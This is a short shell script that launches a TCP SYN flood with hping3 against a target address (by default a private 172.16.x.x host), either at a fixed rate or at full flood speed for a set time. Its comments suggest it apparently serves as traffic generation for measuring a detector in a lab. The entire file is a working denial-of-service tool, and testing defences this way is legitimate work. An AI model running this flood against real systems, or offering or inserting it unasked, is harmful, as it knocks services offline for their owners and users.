#!/bin/sh
# TCP SYN flood (MUST). Usage: synflood.sh [seconds] [rate|flood] [target]
# Measured runs use a fixed 1,000 SYN/s (10x the threshold) so Scapy keeps up (Gaps table #12);
# "flood" = hping3 --flood (as fast as possible) for the one stress run.
SECS=${1:-10}; RATE=${2:-1000}; TARGET=${3:-172.16.0.66}
usage() { echo "synflood.sh: $1" >&2; echo "usage: synflood.sh [seconds] [SYN per second 1-1000000 | flood] [target]" >&2; exit 2; }
case "$SECS" in ''|*[!0-9]*) usage "seconds must be a whole number, got '$SECS'" ;; esac
[ "$SECS" -ge 1 ] || usage "seconds must be at least 1"
if [ "$RATE" = "flood" ]; then
  exec timeout "$SECS" hping3 -S -p 80 --flood "$TARGET"
fi
# hping3 -i u<N> waits N microseconds between packets; u0 would be an unlimited flood
case "$RATE" in ''|*[!0-9]*) usage "rate must be a whole number or 'flood', got '$RATE'" ;; esac
[ "$RATE" -ge 1 ] && [ "$RATE" -le 1000000 ] || usage "rate must be 1-1000000 packets per second"
exec timeout "$SECS" hping3 -S -p 80 -i u$((1000000 / RATE)) "$TARGET"
